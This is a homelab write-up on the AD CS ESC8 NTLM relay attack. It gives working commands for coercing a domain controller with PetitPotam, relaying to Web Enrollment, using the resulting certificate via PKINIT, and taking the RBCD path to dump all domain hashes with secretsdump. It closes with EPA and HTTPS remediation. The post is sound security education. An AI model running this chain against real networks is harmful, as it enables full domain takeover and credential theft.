---
title: "ADCS Attack: ESC8"
pubDatetime: 2026-11-25T00:00:00Z
description: "This post follows the Homelab we setup earlier (Homelab 2), i'll be covering the ESC8 attack in detail , and for the practical example, we'll use our…"
category: "Active Directory Pentesting"
tags:
  - "Active Directory Pentesting"
  - "Active Directory"
  - "Homelab"
---
## Context :

This post follows the Homelab we setup earlier (Homelab 2), i'll be covering the ESC8 attack in detail , and for the practical example, we'll use our homelab, the post is split into 3 sections, first a definition of the attack and the prerequisites for it, then a section for a practical attack and finally a remediation part.

## Definition : ESC8 :

First, before we start let's start by defining what an ESC8 actually is. ESC8 is basically an NTLM relay attack against AD CS , specifically against its HTTP enrollment endpoints ( the /certsrv/ Web Enrollment pages , or the Certificate Enrollment Web Service ).

The problem is simple : these web endpoints accept NTLM authentication , and by default they don't enforce HTTPS or channel binding ( EPA ) . So if we can get a victim to authenticate to us over NTLM , we can just relay that auth straight to the CA and ask for a certificate on behalf of that victim .

The important part is who we relay . Machine accounts can be coerced into authenticating ( PetitPotam , PrinterBug , Coercer … ) , and a Domain Controller's machine account ( DC01$ ) is what we're aiming for . We coerce DC01 --> it authenticates to our relay --> we relay it to the CA's web enrollment --> the CA hands us a certificate for DC01$ .

<img width="1458" height="833" alt="esc8-flow" src="https://github.com/user-attachments/assets/033945e0-cfb4-476a-a02a-b39f8a41a832" />

Now once we get the cert for DC01$ , we use PKINIT to authenticate to the KDC with the cert instead of a password , and we get a TGT back . 

From there we can recover the account's NT hash from the PAC that ships with it , a technique called UnPAC the hash, either way certipy does all of this for us in a single command .

<img width="1750" height="625" alt="esc8-pkinit" src="https://github.com/user-attachments/assets/da32ba91-fec4-4ac0-9bed-04307b502438" />

Here are some quick definitions : 

- **ADCS**: ADCS is Active Directory Certificate Services , basically Microsoft's PKI implementation for AD , it lets domain members request and get issued certificates for stuff like authentication , smart card logon , TLS , etc
- **PKINIT**: PKINIT is just an extension to Kerberos that lets you authenticate with a certificate instead of a password , so instead of the usual AS-REQ with an encrypted timestamp , you send your cert , the KDC checks it against the CA and if it's valid it hands you back a TGT , same as it would with a password .
- **Web Enrollment**: Web Enrollment is the HTTP-based way of requesting certs from the CA , through endpoints like /certsrv/ or the Certificate Enrollment Web Service , it exists so clients don't have to use RPC/DCOM to talk to the CA , but the catch is these endpoints support NTLM auth and don't enforce HTTPS or EPA by default , which is exactly what makes ESC8 possible .

## Prerequisites :

For this attack to work, we first need :

- **1/ A Domain Controller that is coerceable:**

A DC is coercible by default over MS-EFSRPC ( that's the PetitPotam path , any authenticated user can trigger it ) . 

And in our lab the Print Spooler is up too , so PrinterBug works as well . Either way , we just need something that forces DC01 to authenticate to us .

<img width="1141" height="512" alt="image" src="https://github.com/user-attachments/assets/2a59476b-bcfa-4d43-9d23-f6e10fa1a600" />

The coercion in this case is done over RPC, i'll be detailing this later in the NTLM relay section . 

- **2/ An AD CS installed with Web Enrollment ( /certsrv ) reachable over HTTP ( or HTTPS without EPA ):**

We first need a server that has the ADCS role already installed. 

<img width="1246" height="401" alt="image" src="https://github.com/user-attachments/assets/0261fb14-d542-4892-beb2-4e1e648fcf77" />

Once the role is there , we have to make sure **Web Enrollment** is installed too . This is the role service that lets users request their certificates from a web form instead of going through RPC , and it happens to be exactly the endpoint we're going to relay to . 

We can check it straight from the **IIS Manager** : expand Sites > Default Web Site , and if you see the **CertSrv** application sitting there , Web Enrollment is installed .

<img width="1073" height="565" alt="image" src="https://github.com/user-attachments/assets/f57da861-5beb-4778-a944-9f41d19e7012" />

Now we click into that **CertSrv** app and open **Authentication** . The one that matters is **Windows Authentication** , and it's **enabled by  default**. It's what accepts the NTLM we forward from our victim .

<img width="1001" height="359" alt="image" src="https://github.com/user-attachments/assets/8b5bd5a0-44e3-4fd7-b4d1-4e14a1a7fe97" />

One thing worth clearing up : when people call ESC8 an "unauthenticated" attack , they don't mean the CA allows anonymous access . Anonymous Authentication stays off , we never touch it . 

It's unauthenticated because we don't need any domain credentials : we coerce a victim ( like DC01 , over PetitPotam ) into authenticating , and we relay that victim's NTLM . The creds hitting /certsrv are the victim's , not ours .

- **3/ A certificate template that allows client authentication ( example: the default Machine / User templates ):**

ESC8 does NOT need a misconfigured template unlike other ESC attacks. We just need any normal template that the relayed account ( here the computer DC01$ ) can enroll in and that has the Client Authentication EKU . 

<img width="1214" height="612" alt="image" src="https://github.com/user-attachments/assets/78f3f568-bf1d-4bbf-9706-96ef19602ec6" />

The built-in Machine template or DomainController template already does exactly that , which is why we never pass --template : **ntlmrelayx** defaults to Machine for a computer account .

- **4/ PKINIT already configured on the DC :**

This one we don't really configure , it just happens . By default , once a CA is in place , the DC auto-enrolls a certificate for itself and keeps it in its own machine store , the one the KDC uses . From that point on , PKINIT is live on the DC .

- The idea is simple : normally a user proves who they are to the KDC with a secret derived from their password. With PKINIT , they prove it with a **certificate** instead . The user presents their cert to the KDC ( the DC , which already holds its own cert to answer back ) , and the KDC hands them a TGT . Same TGT , just unlocked with a cert instead of a password .

This is useful in the real world for stuff like **smartcard logon** , where people authenticate with a physical card and never type a password .

But it's also exactly what makes our attack work : once we grab a certificate for DC01$ through the relay , we can walk up to the KDC , present it , and get a TGT as DC01$ , without ever knowing its password . No password , no hash , just the cert .



## Attack Section : 


For every ADCS attack , Certipy is the go to for identifying these kind of vulns, we just need valid creds so that we can query the DC for specific CAs that exist.

```bash
certipy find -u 'test' -p 'Password@123' -dc-ip 10.10.10.10 -vulnerable -stdout
```

<img width="1814" height="715" alt="image" src="https://github.com/user-attachments/assets/e9f9d4c0-d1be-481e-b603-81bd02422cca" />

Here it did detect the Web Enrollment over HTTP hence the ESC8 : 

<img width="1497" height="804" alt="image" src="https://github.com/user-attachments/assets/d129a0b0-78ef-41cd-9747-b8eea1cff712" />

First we identify the CA , and the DC :

<img width="1707" height="283" alt="image" src="https://github.com/user-attachments/assets/d429dacb-1afc-4b96-94b6-5b1481eafadf" />

Let's verify if the CA has a web enrollment, by navigating to `http://CA/certsrv`

<img width="1055" height="374" alt="image" src="https://github.com/user-attachments/assets/64888949-18c3-4ac1-94ff-ec862a4fd717" />

Now following the steps we mentioned earlier, first we check if the DC is coerceable, either use coercer or just netexec with the coerce plus Module :

```bash
nxc smb 10.10.10.10 -u '' -p '' -M coerce_plus
``` 

<img width="1762" height="302" alt="image" src="https://github.com/user-attachments/assets/21d5ce1b-ea06-42e7-ba5d-6b6b89cfebff" />

Let's setup our Responder, to capture all connections inside the subnet, from there we check if we can get the machine to authenticate back to us : 

```bash
responder -I virbr-lab
nxc smb 10.10.10.10 -u '' -p '' -M coerce_plus -o LISTENER=10.10.10.1 METHOD=PetitPotam
``` 

<img width="2133" height="768" alt="image" src="https://github.com/user-attachments/assets/6094f352-8e12-43d8-8498-4536fd68cfe6" />

We got the DC01$ NTLMV2 hash, since this is a machine account , cracking it is impossible, since machine account passwords in Active Directory are 120 characters long, so attempting to crack this is useless, but let's relay it to the CA machine and request a Cert using it . 

- NTLMv2: This isn't an actual hash we can use to authenticate directly, unlike an NT hash for example, it's just a response to the NTLM challenge-response authentication. It's tied to the specific challenge the server sent, so the one we captured is useless on its own, we can't replay it later. What we can do instead is relay it live: we sit in the middle, the CA sends a challenge, we pass it to DC01$, DC01$ answers it, and we forward that answer to the CA. The CA thinks we're DC01$. This only works against services that don't enforce signing or channel binding (EPA).

Let's setup our relay server, for this one either use ntlmrelayx or certipy :

```bash
certipy relay -target 'http://10.10.10.20' -template DomainController
```

<img width="1711" height="238" alt="image" src="https://github.com/user-attachments/assets/264392f6-5197-4daf-bab0-51b29f541e8c" />

Now we force the DC to authenticate to us once again : 

```bash
nxc smb 10.10.10.10 -u '' -p '' -M coerce_plus -o LISTENER=10.10.10.1 METHOD=PetitPotam
```

<img width="1994" height="976" alt="image" src="https://github.com/user-attachments/assets/61dfe548-1f4e-4d5c-9512-c5ba6915fa88" />

Perfect now we got a certificate for DC01$ (dc01.pfx), we can use it to request a TGT and extract the NT hash that way . 

```
certipy auth -pfx 'dc01.pfx' -dc-ip 10.10.10.10
```

<img width="1623" height="573" alt="image" src="https://github.com/user-attachments/assets/28ee1794-2d6b-4dfa-8691-e3e38f6f51fd" />

And with the NT hash we are able to dump all the hashes : 

<img width="2129" height="438" alt="image" src="https://github.com/user-attachments/assets/d742eb63-57c7-4f3e-91b7-fe27bc87a1d5" />


### Additional :

Say you got a problem while trying to authenticate via PKINIT, as long as LDAPS is working on the DC you can still get an ldap shell using the dc01.pfx certificate and that way perform RBCD , and dump the hashes that way too .

- **RBCD** : (Resource Based Constrained Delegation) : basically every machine has a list of accounts that are allowed to impersonate users towards it . If we can write to that list on a machine, we add an account we control, and that account can then request a ticket as ANY user (Administrator for example) to that machine, and only that machine . Here we are DC01$, and a machine can edit its own list, so we add our FAKE$ machine account to it, and then ask for a ticket as 2SEC\Administrator to DC01 .

- **PS** : this doesn't work on users that are in the Protected Users group or marked as "sensitive and cannot be delegated", in that case just impersonate another admin that isn't protected . And the reason we create a machine account is that the account doing the impersonation needs an SPN, and machine accounts have one by default .

First we get the ldap shell :

```bash
certipy auth -pfx 'dc01.pfx' -dc-ip 10.10.10.10 -ldap-shell
```

Inside the shell we add a machine account and allow it to delegate to DC01$ :

```bash
add_computer FAKE$ "Passw0rd123!"
set_rbcd DC01$ FAKE$
```

<img width="2994" height="1716" alt="image" src="https://github.com/user-attachments/assets/2582b68f-966d-4fad-ad82-8974dda5a156" />

Now we request a ticket as Administrator to DC01 :

```bash
getST.py -spn 'cifs/DC01.2sec.local' -impersonate Administrateur -dc-ip 10.10.10.10 '2sec.local/FAKE$:Passw0rd123!'
```

<img width="4342" height="604" alt="image" src="https://github.com/user-attachments/assets/97d3b2e6-b2ac-48cb-93ee-7956e2f47e70" />

And we use that ticket to dump the hashes :

```bash
export KRB5CCNAME=administrateur@cifs_DC01.2sec.local@2SEC.LOCAL.ccache
secretsdump.py -k -no-pass -dc-ip 10.10.10.10 -target-ip 10.10.10.10 '2sec.local/Administrateur@DC01.2sec.local' -just-dc
```

<img width="4498" height="976" alt="image" src="https://github.com/user-attachments/assets/5ca9f44d-ccca-4879-a5d8-3f346a25b89a" />

And we are able to dump all users that way again. 


## Remediation : 

Now for the remediation, we should have HTTPS + EPA Required : 

IIS Manager --> Sites --> Default Web Site --> CertSrv --> Authentication --> right-click Windows Authentication --> Advanced Settings --> set Extended Protection = Required.

<img width="1146" height="621" alt="image" src="https://github.com/user-attachments/assets/08e8d9b4-82e7-4a12-9e8b-515cf1e0e091" />

Same CertSrv vdir --> SSL Settings --> tick Require SSL (forces HTTPS; needs a cert bound to :443 on the site).

<img width="754" height="342" alt="image" src="https://github.com/user-attachments/assets/44edc564-d8c5-431d-8393-a2a245f67644" />

We won't be able to enable HTTPS , unless we have a Certificate bound to port 443, right now we don't have one , the easiest way to have one for this lab , is to create a self signed cert, and bound it . 

IIS Manager --> click the server node (top, "CA01") --> Server Certificates --> right panel Create Self-Signed Certificate --> give it a name. Done.

<img width="901" height="453" alt="image" src="https://github.com/user-attachments/assets/4680d45a-e6fc-494e-959e-6bd005224fb5" />

From there we add the HTTPS binding: select Default Web Site --> right panel Bindings… --> Add --> Type = https, Port = 443, SSL certificate = the one from step 1 --> OK.

<img width="1023" height="642" alt="image" src="https://github.com/user-attachments/assets/4f2a512d-db01-490c-8df3-4a23d8819382" />

We make sure to specify the Cert we created earlier , then we just hit OK . 

Now we just go back to CertSrv --> SSL Settings then Require SSL is clickable.

<img width="1109" height="578" alt="image" src="https://github.com/user-attachments/assets/73842781-1c20-4a18-a9b8-4388fbdcc45e" />

Now if we check with certipy again : 

<img width="1392" height="821" alt="image" src="https://github.com/user-attachments/assets/2868516f-ea9d-4e63-beea-7d2c2f571dc2" />

We don't have the HTTP Web enrollment anymore :)

<img width="2151" height="680" alt="image" src="https://github.com/user-attachments/assets/46104255-49c1-4641-9939-cd7d5aff7b18" />

If we try the relay , we can see we still manage to coerce DC01$ , but the relayed NTLM auth just gets refused now , no certificate for us :) 
